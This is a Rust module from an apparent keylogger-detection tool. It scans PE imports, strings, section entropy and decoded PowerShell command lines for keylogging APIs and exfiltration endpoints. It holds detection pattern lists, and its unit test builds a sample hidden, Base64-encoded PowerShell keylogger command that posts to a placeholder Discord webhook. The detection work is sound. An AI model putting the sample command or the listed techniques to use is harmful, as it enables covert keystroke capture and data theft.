use crate::models::PeAnalysisSummary;
use aho_corasick::{AhoCorasick, AhoCorasickBuilder};
use object::read::pe::{ImageThunkData, PeFile, PeFile32, PeFile64};
use object::{NameOrOrdinal, Object, ObjectSection};
use parking_lot::RwLock;
use std::collections::{HashMap, HashSet};
use std::fs;
use std::path::Path;
use std::sync::LazyLock;
use std::time::UNIX_EPOCH;

const MAX_READ_BYTES: usize = 24 * 1024 * 1024; // 24 MB cap for string scanning

#[derive(Hash, PartialEq, Eq)]
struct FileCacheKey {
    path_lower: String,
    len: u64,
    mtime_secs: u64,
}

#[derive(Clone)]
pub struct CachedFileAnalysis {
    pub blake3_hash: String,
    pub pe_summary: PeAnalysisSummary,
    pub strings_scanned: bool,
}

static PE_CACHE: LazyLock<RwLock<HashMap<FileCacheKey, CachedFileAnalysis>>> =
    LazyLock::new(|| RwLock::new(HashMap::new()));

struct PatternBank {
    ac_keylog: AhoCorasick,
    keylog_labels: Vec<&'static str>,
    ac_exfil: AhoCorasick,
    exfil_labels: Vec<&'static str>,
}

static PATTERNS: LazyLock<PatternBank> = LazyLock::new(|| {
    let keylog_specs: &[(&str, &str)] = &[
        ("setwindowshookex", "String: SetWindowsHookEx"),
        ("wh_keyboard_ll", "String: WH_KEYBOARD_LL"),
        ("lowlevelkeyboardproc", "String: LowLevelKeyboardProc"),
        ("getasynckeystate", "String: GetAsyncKeyState"),
        ("registerrawinputdevices", "String: RegisterRawInputDevices"),
        ("getrawinputdata", "String: GetRawInputData"),
        ("ridev_inputsink", "String: RIDEV_INPUTSINK"),
        ("pynput.keyboard", "Python: pynput.keyboard"),
        ("from pynput", "Python: pynput"),
        ("import keyboard", "Python: keyboard module"),
        ("keyboard.on_press", "Python: keyboard.on_press"),
        ("keyboard.hook", "Python: keyboard.hook"),
        ("pyhook", "Python: pyHook"),
        ("pywinhook", "Python: pyWinhook"),
        ("keystrokes.txt", "Keyword: keystrokes.txt"),
        ("keylog.txt", "Keyword: keylog.txt"),
        ("keylog.log", "Keyword: keylog.log"),
        ("[backspace]", "Log format: [BACKSPACE]"),
        ("[caps lock]", "Log format: [CAPS LOCK]"),
        ("addclipboardformatlistener", "String: AddClipboardFormatListener"),
        ("setclipboardviewer", "String: SetClipboardViewer"),
        ("getkeyboardstate", "String: GetKeyboardState"),
        ("tounicodeex", "String: ToUnicodeEx"),
        ("inputhook(", "AHK: InputHook"),
        ("dllcall(\"setwindowshookex", "AHK: DllCall SetWindowsHookEx"),
        ("dllcall(\"user32\\getasynckeystate", "AHK: DllCall GetAsyncKeyState"),
    ];

    let exfil_specs: &[(&str, &str)] = &[
        ("discord.com/api/webhooks", "Discord Webhook Exfil"),
        ("discordapp.com/api/webhooks", "Discord Webhook Exfil"),
        ("api.telegram.org/bot", "Telegram Bot Exfil"),
        ("smtp.gmail.com", "Gmail SMTP Exfil"),
        ("smtp.office365.com", "Office365 SMTP Exfil"),
        ("hooks.slack.com", "Slack Webhook Exfil"),
        ("pastebin.com/api", "Pastebin API Exfil"),
        ("smtplib.smtp", "Python SMTP Exfil"),
        ("net.mail.smtpclient", ".NET SMTP Exfil"),
    ];

    let ac_keylog = AhoCorasickBuilder::new()
        .ascii_case_insensitive(true)
        .build(keylog_specs.iter().map(|(p, _)| *p))
        .expect("build keylog AC");
    let ac_exfil = AhoCorasickBuilder::new()
        .ascii_case_insensitive(true)
        .build(exfil_specs.iter().map(|(p, _)| *p))
        .expect("build exfil AC");

    PatternBank {
        ac_keylog,
        keylog_labels: keylog_specs.iter().map(|(_, l)| *l).collect(),
        ac_exfil,
        exfil_labels: exfil_specs.iter().map(|(_, l)| *l).collect(),
    }
});

pub fn analyze_binary_file(path: &str, scan_strings: bool) -> CachedFileAnalysis {
    if path.is_empty() {
        return CachedFileAnalysis {
            blake3_hash: String::new(),
            pe_summary: PeAnalysisSummary::default(),
            strings_scanned: scan_strings,
        };
    }

    let meta = match fs::metadata(path) {
        Ok(m) if m.is_file() => m,
        _ => {
            return CachedFileAnalysis {
                blake3_hash: String::new(),
                pe_summary: PeAnalysisSummary::default(),
                strings_scanned: scan_strings,
            };
        }
    };

    let mtime_secs = meta
        .modified()
        .ok()
        .and_then(|t| t.duration_since(UNIX_EPOCH).ok())
        .map(|d| d.as_secs())
        .unwrap_or(0);

    let key = FileCacheKey {
        path_lower: path.to_ascii_lowercase(),
        len: meta.len(),
        mtime_secs,
    };

    if let Some(cached) = PE_CACHE.read().get(&key) {
        if !scan_strings || cached.strings_scanned || meta.len() == 0 {
            return cached.clone();
        }
    }

    let bytes = match read_capped_file(path, MAX_READ_BYTES) {
        Ok(b) => b,
        Err(_) => {
            return CachedFileAnalysis {
                blake3_hash: String::new(),
                pe_summary: PeAnalysisSummary::default(),
                strings_scanned: scan_strings,
            };
        }
    };

    let blake3_hash = blake3::hash(&bytes).to_hex().to_string();
    let mut summary = PeAnalysisSummary::default();

    // Check if this is a text script rather than a PE binary
    let lower_path = path.to_ascii_lowercase();
    if is_script_extension(&lower_path) {
        let text = String::from_utf8_lossy(&bytes);
        scan_script_text(&text, path, &mut summary);
    } else if bytes.len() >= 64 && &bytes[0..2] == b"MZ" {
        parse_pe_bytes(&bytes, &mut summary);
        if scan_strings {
            scan_binary_strings(&bytes, &mut summary);
        }
    }

    let result = CachedFileAnalysis {
        blake3_hash,
        pe_summary: summary,
        strings_scanned: scan_strings,
    };
    PE_CACHE.write().insert(key, result.clone());
    result
}

/// Inspects a process command line for script interpreters (Python, PowerShell, WSH, AHK, Node, MSHTA)
/// and scans referenced script files or inline / Base64-encoded PowerShell payloads.
pub fn analyze_cmdline_and_scripts(
    exe_name: &str,
    command_line: &str,
    summary: &mut PeAnalysisSummary,
) {
    if command_line.trim().is_empty() {
        return;
    }

    let exe_lower = exe_name.to_ascii_lowercase();
    let is_interpreter = matches!(
        exe_lower.as_str(),
        "python.exe"
            | "pythonw.exe"
            | "py.exe"
            | "powershell.exe"
            | "pwsh.exe"
            | "wscript.exe"
            | "cscript.exe"
            | "mshta.exe"
            | "autohotkey.exe"
            | "autohotkey64.exe"
            | "autohotkey32.exe"
            | "autohotkeyu64.exe"
            | "node.exe"
            | "cmd.exe"
            | "rundll32.exe"
            | "regsvr32.exe"
    );

    if !is_interpreter {
        return;
    }

    // 1. Scan raw command line directly for inline keyloggers
    scan_script_text(command_line, "(command line)", summary);

    // 2. Decode PowerShell -EncodedCommand / -enc Base64 UTF-16LE payloads
    if exe_lower == "powershell.exe" || exe_lower == "pwsh.exe" {
        if let Some(decoded) = try_decode_powershell_encoded_command(command_line) {
            scan_script_text(&decoded, "(PowerShell -EncodedCommand)", summary);
        }
    }

    // 3. Extract script file paths from command line tokens and scan the actual script file
    for token in split_cmdline_tokens(command_line).into_iter().skip(1) {
        let cleaned = token.trim_matches('"').trim_matches('\'');
        if is_script_extension(&cleaned.to_ascii_lowercase()) && Path::new(cleaned).is_file() {
            if let Ok(bytes) = read_capped_file(cleaned, 2 * 1024 * 1024) {
                let text = String::from_utf8_lossy(&bytes);
                scan_script_text(&text, cleaned, summary);
            }
        }
    }
}

pub fn analyze_pe_imports_quick(path: &str) -> Vec<String> {
    let cached = analyze_binary_file(path, false);
    let s = &cached.pe_summary;
    let mut apis = Vec::new();
    apis.extend(s.hook_apis.iter().cloned());
    apis.extend(s.polling_apis.iter().cloned());
    apis.extend(s.raw_input_apis.iter().cloned());
    apis
}

fn parse_pe_bytes(bytes: &[u8], summary: &mut PeAnalysisSummary) {
    if let Ok(pe64) = PeFile64::parse(bytes) {
        inspect_pe_generic(&pe64, bytes, summary);
    } else if let Ok(pe32) = PeFile32::parse(bytes) {
        inspect_pe_generic(&pe32, bytes, summary);
    }
}

fn inspect_pe_generic<'data, H>(
    pe: &PeFile<'data, H>,
    raw_bytes: &[u8],
    summary: &mut PeAnalysisSummary,
) where
    H: object::read::pe::ImageNtHeaders,
{
    let mut imported_names: HashSet<String> = HashSet::new();

    // Standard imports via Object trait
    if let Ok(imports) = pe.imports() {
        for imp in imports.into_iter().flatten() {
            if let NameOrOrdinal::Name(name_bytes) = imp.name() {
                if let Ok(name) = std::str::from_utf8(name_bytes) {
                    imported_names.insert(name.to_string());
                }
            }
        }
    }

    // Delay-load imports via PeFile data directories
    if let Ok(Some(delay_table)) = pe.data_directories().delay_load_import_table(raw_bytes, &pe.section_table()) {
        if let Ok(mut descs) = delay_table.descriptors() {
            while let Ok(Some(desc)) = descs.next() {
                let int_rva = desc.import_name_table_rva.get(object::LittleEndian);
                if let Ok(mut thunks) = delay_table.thunks(int_rva) {
                    while let Ok(Some(thunk)) = thunks.next::<H>() {
                        if !thunk.is_ordinal() {
                            if let Ok((_, name_bytes)) = delay_table.hint_name(thunk.address()) {
                                if let Ok(name) = std::str::from_utf8(name_bytes) {
                                    imported_names.insert(name.to_string());
                                }
                            }
                        }
                    }
                }
            }
        }
    }

    for api in &imported_names {
        classify_imported_api(api, summary);
    }

    // Section entropy & packer detection
    let known_packers = [
        "upx0", "upx1", "upx2", ".vmp0", ".vmp1", ".vmp2", ".themida", ".aspack", ".adata",
        ".mpress1", ".mpress2", ".petite", ".enigma1", ".enigma2", ".nsp0", ".nsp1",
    ];

    for section in pe.sections() {
        let sec_name = section
            .name()
            .map(|n| n.trim_matches('\0').to_ascii_lowercase())
            .unwrap_or_default();

        for packer in known_packers {
            if sec_name == packer || sec_name.starts_with(packer) {
                push_unique(&mut summary.packer_names, sec_name.clone());
            }
        }

        // Skip resource/relocation/debug sections when measuring packing entropy so legitimate apps
        // with embedded PNG icons, fonts, or compressed assets do not trigger false "High Entropy" alerts.
        let is_non_code_asset_section = matches!(
            sec_name.as_str(),
            ".rsrc" | ".reloc" | ".pdata" | ".xdata" | ".debug" | ".tls" | ".idata" | ".edata"
        );
        if !is_non_code_asset_section {
            if let Ok(data) = section.data() {
                if data.len() >= 4096 {
                    let ent = shannon_entropy(data);
                    if ent > summary.max_section_entropy {
                        summary.max_section_entropy = ent;
                    }
                }
            }
        }
    }
}

fn classify_imported_api(api: &str, summary: &mut PeAnalysisSummary) {
    match api {
        "SetWindowsHookExW" | "SetWindowsHookExA" | "CallNextHookEx" | "SetWinEventHook" => {
            push_unique(&mut summary.hook_apis, api.to_string());
        }
        "GetAsyncKeyState"
        | "GetKeyState"
        | "GetKeyboardState"
        | "GetKeyboardLayout"
        | "ToUnicode"
        | "ToUnicodeEx"
        | "ToAscii"
        | "ToAsciiEx"
        | "MapVirtualKeyW"
        | "MapVirtualKeyA"
        | "MapVirtualKeyExW"
        | "MapVirtualKeyExA" => {
            push_unique(&mut summary.polling_apis, api.to_string());
        }
        "RegisterRawInputDevices"
        | "GetRawInputData"
        | "GetRawInputBuffer"
        | "DirectInput8Create"
        | "HidD_GetInputReport"
        | "HidP_GetUsages" => {
            push_unique(&mut summary.raw_input_apis, api.to_string());
        }
        "AddClipboardFormatListener" | "SetClipboardViewer" | "GetClipboardData" => {
            push_unique(&mut summary.clipboard_apis, api.to_string());
        }
        "GetForegroundWindow" | "GetWindowTextW" | "GetWindowTextA" => {
            push_unique(&mut summary.window_tracking_apis, api.to_string());
        }
        "BitBlt" | "CreateCompatibleBitmap" => {
            push_unique(&mut summary.screen_capture_apis, api.to_string());
        }
        "GetProcAddress" | "LoadLibraryW" | "LoadLibraryA" | "LoadLibraryExW"
        | "LdrGetProcedureAddress" => {
            push_unique(&mut summary.dynamic_resolve_apis, api.to_string());
        }
        _ => {}
    }
}

fn scan_binary_strings(bytes: &[u8], summary: &mut PeAnalysisSummary) {
    // Plain API name strings in a PE binary only indicate dynamic GetProcAddress evasion when:
    // (1) the API is NOT already in the standard IAT, AND
    // (2) the binary actually imports dynamic resolution APIs (GetProcAddress/LoadLibrary).
    let has_dyn_resolve = !summary.dynamic_resolve_apis.is_empty();
    let should_record = |label: &str, s: &PeAnalysisSummary| -> bool {
        match label {
            "String: SetWindowsHookEx" => has_dyn_resolve && s.hook_apis.is_empty(),
            "String: GetAsyncKeyState"
            | "String: GetKeyboardState"
            | "String: ToUnicodeEx" => has_dyn_resolve && s.polling_apis.is_empty(),
            "String: RegisterRawInputDevices" | "String: GetRawInputData" => {
                has_dyn_resolve && s.raw_input_apis.is_empty()
            }
            "String: AddClipboardFormatListener" | "String: SetClipboardViewer" => {
                has_dyn_resolve && s.clipboard_apis.is_empty()
            }
            "String: WH_KEYBOARD_LL" | "String: LowLevelKeyboardProc" => {
                has_dyn_resolve || !s.hook_apis.is_empty()
            }
            _ => true,
        }
    };

    // Scan raw ASCII bytes directly with Aho-Corasick
    for mat in PATTERNS.ac_keylog.find_iter(bytes) {
        let label = PATTERNS.keylog_labels[mat.pattern().as_usize()];
        if should_record(label, summary) {
            push_unique(&mut summary.matched_signatures, label.to_string());
        }
        if label.contains("RIDEV_INPUTSINK") {
            summary.has_input_sink_pattern = true;
        }
    }
    for mat in PATTERNS.ac_exfil.find_iter(bytes) {
        let label = PATTERNS.exfil_labels[mat.pattern().as_usize()];
        push_unique(&mut summary.exfil_indicators, label.to_string());
    }

    // Also scan UTF-16LE embedded strings (common in .NET / C# / Win32 wide strings)
    // Extract compact ASCII projection of UTF-16LE runs for binaries <= 6MB
    if bytes.len() <= 6 * 1024 * 1024 {
        let mut ascii_from_utf16 = Vec::with_capacity(bytes.len() / 8);
        let mut i = 0;
        while i + 1 < bytes.len() {
            let lo = bytes[i];
            let hi = bytes[i + 1];
            if hi == 0 && (0x20..=0x7E).contains(&lo) {
                ascii_from_utf16.push(lo);
            } else if !ascii_from_utf16.ends_with(b" ") {
                ascii_from_utf16.push(b' ');
            }
            i += 2;
        }
        for mat in PATTERNS.ac_keylog.find_iter(&ascii_from_utf16) {
            let label = PATTERNS.keylog_labels[mat.pattern().as_usize()];
            if should_record(label, summary) {
                push_unique(&mut summary.matched_signatures, label.to_string());
            }
        }
        for mat in PATTERNS.ac_exfil.find_iter(&ascii_from_utf16) {
            let label = PATTERNS.exfil_labels[mat.pattern().as_usize()];
            push_unique(&mut summary.exfil_indicators, label.to_string());
        }
    }
}

pub fn scan_script_text(text: &str, source_label: &str, summary: &mut PeAnalysisSummary) {
    let bytes = text.as_bytes();
    let mut found_any = false;
    for mat in PATTERNS.ac_keylog.find_iter(bytes) {
        let label = PATTERNS.keylog_labels[mat.pattern().as_usize()];
        push_unique(&mut summary.script_matches, label.to_string());
        found_any = true;
    }
    for mat in PATTERNS.ac_exfil.find_iter(bytes) {
        let label = PATTERNS.exfil_labels[mat.pattern().as_usize()];
        push_unique(&mut summary.exfil_indicators, label.to_string());
        found_any = true;
    }
    if found_any && summary.scanned_script_path.is_none() {
        summary.scanned_script_path = Some(source_label.to_string());
    }
}

fn shannon_entropy(data: &[u8]) -> f64 {
    if data.is_empty() {
        return 0.0;
    }
    let mut counts = [0u64; 256];
    for &b in data {
        counts[b as usize] += 1;
    }
    let len = data.len() as f64;
    let mut entropy = 0.0;
    for &c in &counts {
        if c > 0 {
            let p = c as f64 / len;
            entropy -= p * p.log2();
        }
    }
    entropy
}

fn read_capped_file(path: &str, max_bytes: usize) -> std::io::Result<Vec<u8>> {
    use std::io::Read;
    let mut f = fs::File::open(path)?;
    let len = f.metadata().map(|m| m.len() as usize).unwrap_or(max_bytes);
    let to_read = len.min(max_bytes);
    let mut buf = vec![0u8; to_read];
    let mut total = 0;
    while total < to_read {
        let n = f.read(&mut buf[total..])?;
        if n == 0 {
            break;
        }
        total += n;
    }
    buf.truncate(total);
    Ok(buf)
}

fn is_script_extension(lower: &str) -> bool {
    lower.ends_with(".py")
        || lower.ends_with(".pyw")
        || lower.ends_with(".ps1")
        || lower.ends_with(".vbs")
        || lower.ends_with(".vbe")
        || lower.ends_with(".js")
        || lower.ends_with(".jse")
        || lower.ends_with(".ahk")
        || lower.ends_with(".bat")
        || lower.ends_with(".cmd")
        || lower.ends_with(".hta")
}

fn split_cmdline_tokens(cmdline: &str) -> Vec<String> {
    let mut tokens = Vec::new();
    let mut cur = String::new();
    let mut in_quotes = false;
    for ch in cmdline.chars() {
        match ch {
            '"' => in_quotes = !in_quotes,
            c if c.is_whitespace() && !in_quotes => {
                if !cur.is_empty() {
                    tokens.push(std::mem::take(&mut cur));
                }
            }
            c => cur.push(c),
        }
    }
    if !cur.is_empty() {
        tokens.push(cur);
    }
    tokens
}

fn try_decode_powershell_encoded_command(cmdline: &str) -> Option<String> {
    let tokens = split_cmdline_tokens(cmdline);
    for i in 0..tokens.len().saturating_sub(1) {
        let flag = tokens[i].to_ascii_lowercase();
        if flag == "-enc" || flag == "-encodedcommand" || flag == "-e" || flag == "/enc" {
            let b64 = tokens[i + 1].trim();
            if let Some(raw) = decode_base64(b64) {
                if raw.len() >= 4 && raw.len() % 2 == 0 {
                    let u16s: Vec<u16> = raw
                        .chunks_exact(2)
                        .map(|c| u16::from_le_bytes([c[0], c[1]]))
                        .collect();
                    return Some(String::from_utf16_lossy(&u16s));
                } else {
                    return Some(String::from_utf8_lossy(&raw).into_owned());
                }
            }
        }
    }
    None
}

fn decode_base64(input: &str) -> Option<Vec<u8>> {
    let mut out = Vec::with_capacity(input.len() * 3 / 4);
    let mut buf = 0u32;
    let mut bits = 0u8;
    for b in input.bytes() {
        let val = match b {
            b'A'..=b'Z' => b - b'A',
            b'a'..=b'z' => b - b'a' + 26,
            b'0'..=b'9' => b - b'0' + 52,
            b'+' => 62,
            b'/' => 63,
            b'=' | b'\r' | b'\n' | b' ' => continue,
            _ => return None,
        };
        buf = (buf << 6) | (val as u32);
        bits += 6;
        if bits >= 8 {
            bits -= 8;
            out.push(((buf >> bits) & 0xFF) as u8);
        }
    }
    Some(out)
}

fn push_unique(vec: &mut Vec<String>, item: String) {
    if !vec.iter().any(|x| x == &item) {
        vec.push(item);
    }
}

#[cfg(test)]
mod tests {
    use super::*;

    #[test]
    fn detects_powershell_base64_keylogger() {
        // PowerShell UTF-16LE encoded snippet containing GetAsyncKeyState + Discord webhook
        let ps = "Add-Type '[DllImport(\"user32.dll\")] public static extern short GetAsyncKeyState(int vKey);'; Invoke-RestMethod https://discord.com/api/webhooks/123/abc";
        let utf16: Vec<u8> = ps.encode_utf16().flat_map(|u| u.to_le_bytes()).collect();
        let b64 = encode_base64_for_test(&utf16);
        let cmdline = format!("powershell.exe -WindowStyle Hidden -enc {}", b64);

        let mut summary = PeAnalysisSummary::default();
        analyze_cmdline_and_scripts("powershell.exe", &cmdline, &mut summary);

        assert!(!summary.script_matches.is_empty(), "should detect GetAsyncKeyState");
        assert!(!summary.exfil_indicators.is_empty(), "should detect Discord webhook");
    }

    fn encode_base64_for_test(data: &[u8]) -> String {
        const TABLE: &[u8] = b"ABCDEFGHIJKLMNOPQRSTUVWXYZabcdefghijklmnopqrstuvwxyz0123456789+/";
        let mut out = String::new();
        for chunk in data.chunks(3) {
            let b0 = chunk[0] as u32;
            let b1 = *chunk.get(1).unwrap_or(&0) as u32;
            let b2 = *chunk.get(2).unwrap_or(&0) as u32;
            let triple = (b0 << 16) | (b1 << 8) | b2;
            out.push(TABLE[((triple >> 18) & 0x3F) as usize] as char);
            out.push(TABLE[((triple >> 12) & 0x3F) as usize] as char);
            if chunk.len() > 1 {
                out.push(TABLE[((triple >> 6) & 0x3F) as usize] as char);
            } else {
                out.push('=');
            }
            if chunk.len() > 2 {
                out.push(TABLE[(triple & 0x3F) as usize] as char);
            } else {
                out.push('=');
            }
        }
        out
    }
}
